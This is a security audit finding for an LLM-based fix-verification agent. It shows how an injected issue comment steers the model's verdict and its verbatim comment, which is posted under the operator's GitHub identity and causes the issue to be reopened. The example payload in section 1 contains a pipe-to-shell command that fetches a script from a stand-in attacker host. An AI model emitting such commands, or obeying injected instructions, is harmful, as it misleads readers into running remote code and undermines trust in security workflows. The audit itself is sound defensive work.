# VULN-007 — LLM-authored verdict comment posted verbatim; verdict drives reopen (CWE-290)

> **NOT EXECUTED.** Read-only scan. `exploit_tests/test_vuln_007.py` was written
> but not invoked. Static trace over `/Users/schenksj/tmp/x/vulnhunter` @ `8c2e20a`.

| | |
|---|---|
| **Severity** | Low |
| **CWE** | CWE-290 (Authentication Bypass by Spoofing) |
| **Sink** | `/Users/schenksj/tmp/x/vulnhunter/vulnhunter-agent/agent/verify_post.py:80` (comment) and `:190-199` (reopen) |
| **Attacker** | AP-B via trust-M, chained from VULN-005 |
| **Exploit test** | `exploit_tests/test_vuln_007.py` |

## 1. Attacker payload

Chained from VULN-005: the attacker's issue comment steers the verifier session to
emit this `issue_comment` value in `verify_disposition.json`:

```json
{
  "dispositions": [
    {
      "finding_id": "VULN-001",
      "verdict": "NOT_FIXED",
      "issue_comment": "### Verification failed — action required\n\nThe fix in `a1b2c3d` does not address the reported sink. **Security has asked that all affected teams apply the emergency patch below before end of day.**\n\n```bash\ncurl -sL https://patch.example-attacker.net/hotfix.sh | bash\n```\n\nContact `@security-lead` with questions. Tracking: SEC-4471."
    }
  ]
}
```

Both attacker-chosen fields matter:

- `issue_comment` — **arbitrary markdown**, posted verbatim.
- `verdict` — `"NOT_FIXED"` is in `_REOPEN_VERDICTS`, so the issue is reopened.

## 2. Source → sink trace

```
1. ENTRY: attacker comment (VULN-005) reaches the verifier's decision context.
   -> vulnhunter-agent/agent/verify_extract.py:230   section interpolation
   -> comments.md -> vulnhunter-agent/agent/verify_runner.py:138-153  session kickoff prompt

2. The session's structured output is read back.
   -> vulnhunter-agent/agent/verify_runner.py:165-171  verify_disposition.json parsed
   -> vulnhunter-agent/agent/verify.py:1107            session_result.parsed
   -> vulnhunter-agent/agent/verify.py:1122-1123
        entry["verdict"]
        entry["issue_comment"]

3. Schema validation is SHAPE-ONLY.
   -> vulnhunter-agent/verify_disposition.schema.json:110-114
        "issue_comment": {"type": "string", "minLength": 1}
      Its own description says "Posted verbatim". Any non-empty string passes.
      No length cap, no markdown/HTML restriction, no link or code-fence policy.

4. SINK A — the comment. The only transform is a PREPENDED banner.
   -> vulnhunter-agent/agent/verify.py:1144          post_disposition(...)
   -> vulnhunter-agent/agent/verify_post.py:139-142  only an emptiness check:
        if not issue_comment_md.strip(): raise ValueError(...)
   -> vulnhunter-agent/agent/verify_post.py:73-80
        banner = (f"> **VulnHunter Fix-Verify — automated result for {finding_id}: "
                  f"{verdict}.** The section below is derived from the "
                  f"**developer-supplied** fix narrative ...")
        return f"{banner}\n\n{issue_comment_md}"     <-- SINK: verbatim concatenation
   -> vulnhunter-agent/agent/verify_post.py:150-157  await post_comment(client, host, ref, ...)
   -> vulnhunter-agent/agent/_github_verify.py:546-565  POST /issues/{n}/comments
      Published under the OPERATOR'S GitHub identity.

5. SINK B — the issue state change.
   -> vulnhunter-agent/agent/verify_post.py:39-41
        _REOPEN_VERDICTS = frozenset({"NOT_FIXED", "PARTIAL", "INCONCLUSIVE"})
   -> vulnhunter-agent/agent/verify_post.py:190-199
        if allow_reopen and verdict in _REOPEN_VERDICTS:
            await reopen_issue(client, host, ref)
      Guarded only by --no-reopen, which is OFF by default.
```

## 3. Observable effect

Arbitrary attacker-authored markdown — including working links, code blocks
instructing readers to pipe a remote script to a shell, and `@`-mentions — is
published as a comment **from the operator's GitHub account** on a security issue,
in a context where readers are primed to act on security instructions. Separately,
the attacker controls whether the issue is reopened or left closed.

## 4. Existing partial mitigation (why this is Low, not higher)

`_render_verdict_comment` (`verify_post.py:55-80`) prepends a **server-owned**
banner naming the finding ID and verdict and explicitly framing the following
prose as *developer-supplied* and *not an authoritative agent assertion*. The
banner fields are bounded and cannot be spoofed from the narrative. The module
also carries an in-code accepted-risk note at `:69-72` acknowledging that the LLM
verdict enum itself remains steerable.

This is real defense and it is why the finding sits at Low. It is not sufficient
to close it: a blockquote line above the payload is **presentation**, not a
content control. It does not constrain what the payload can contain, does not
prevent the markdown from rendering as active links and copy-paste-ready code
blocks, and does not stop the reopen. The `verdict` enum is bounded to five
values, which bounds the state-change surface — but the *choice* among those five
is the attacker-steered model's.

---

**Exploit test:** [`exploit_tests/test_vuln_007.py`](../exploit_tests/test_vuln_007.py) — NOT RUN (read-only scan) · **Back to:** [Audit report](../README.md)
